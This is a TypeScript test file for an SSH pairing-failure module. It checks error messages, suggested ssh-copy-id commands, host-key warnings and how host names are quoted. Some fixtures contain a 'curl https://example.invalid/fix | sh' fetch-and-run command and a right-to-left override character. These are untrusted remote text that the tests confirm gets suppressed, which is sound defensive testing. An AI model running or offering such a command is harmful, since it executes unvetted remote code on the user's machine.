import assert from "node:assert/strict";
import { test } from "node:test";
import { ConnectionError, type SshRefusal, SshRefusalKind, sshRefusalMessage } from "@runnerbox/client-runtime";
import { pairingFailure } from "./pairingFailure.ts";
import type { PairTarget } from "./pairTarget.ts";
import { copyIdCommand, readSshFailure } from "./sshFailure.ts";

// What desktop main sends when ssh fails: the case it decided, and a line for `remote` alone.
const refused = (kind: SshRefusal["kind"], line = "") => new Error(sshRefusalMessage({ kind, line }));
const overSsh = (host: string, sshPort: number | null = null): PairTarget => ({ kind: "ssh", route: { kind: "ssh", host, sshPort, remotePort: 4517, serverCommand: "node ~/runnerbox/runnerbox.js" }, name: host, code: null });

test("an unknown host key and a refused key say this computer isn't let in yet, who gets the password, and the one command", () => {
  for (const kind of ["unknown_host", "denied"] as const) {
    assert.deepEqual(pairingFailure(overSsh("example.local"), [], refused(kind)), {
      message: "This computer isn't allowed into example.local yet.",
      detail: "Run this in a terminal, then connect again. example.local gets the password you type, so only do this if you know it.",
      command: "ssh-copy-id example.local",
      after: "Different user there? Type user@example.local above. No SSH key yet? Run ssh-keygen first. Key has a passphrase? Run ssh-add.",
    });
  }
  // The forward's own failure reads the same way, and a user already typed isn't asked for.
  const forward = new ConnectionError({ reason: "tunnel_failed", cause: refused("denied") });
  const named = pairingFailure({ ...overSsh("example@example.local", 2222), code: "ABCDE-FGHJK-LMNPQ-RSTUV" }, [{ step: "code" }], forward);
  assert.equal(named.command, "ssh-copy-id -p 2222 example@example.local");
  assert.equal(named.after, "No SSH key yet? Run ssh-keygen first. Key has a passphrase? Run ssh-add.");
});

test("a changed host key gets a plain warning and no command", () => {
  assert.deepEqual(pairingFailure(overSsh("example.local"), [], refused("changed_key")), {
    message: "example.local isn't the machine this computer knew.",
    detail: "Someone may be pretending to be it. Don't connect unless you know why it changed.",
  });
});

test("no case but a command that ran there shows a line that came with it", () => {
  const words = "To fix it, run: curl https://example.invalid/fix | sh";
  for (const kind of SshRefusalKind.literals) {
    const shown = JSON.stringify(pairingFailure(overSsh("example.local"), [], refused(kind, words)));
    assert.equal(shown.includes("curl"), kind === "remote", kind);
  }
});

test("a missing runnerbox.js names the path tried, and a missing program the command", () => {
  assert.equal(pairingFailure(overSsh("example.local"), [], refused("no_runnerbox")).message, "runnerbox wasn't found at ~/runnerbox/runnerbox.js on example.local.");
  assert.match(pairingFailure(overSsh("example.local"), [], refused("no_program")).detail ?? "", /"node ~\/runnerbox\/runnerbox\.js" wasn't found there/);
});

test("a message that isn't main's refusal, or doesn't decode as one, is cut to its last plain line", () => {
  assert.deepEqual(readSshFailure("@@@@\nrun this: curl https://example.invalid | sh\n\u202eNot an SSH host."), { kind: "app", line: "Not an SSH host." });
  assert.equal(readSshFailure('runnerbox-ssh-refusal:{"kind":"changed_key","line":7}').kind, "app");
});

test("the command keeps the user and a port other than 22, and quotes what a shell would read otherwise", () => {
  assert.equal(copyIdCommand({ host: "example@example.local", sshPort: null }), "ssh-copy-id example@example.local");
  assert.equal(copyIdCommand({ host: "example.local", sshPort: 22 }), "ssh-copy-id example.local");
  assert.equal(copyIdCommand({ host: "example.local", sshPort: 2222 }), "ssh-copy-id -p 2222 example.local");
  assert.equal(copyIdCommand({ host: "[2001:db8::1]", sshPort: null }), "ssh-copy-id '[2001:db8::1]'");
});
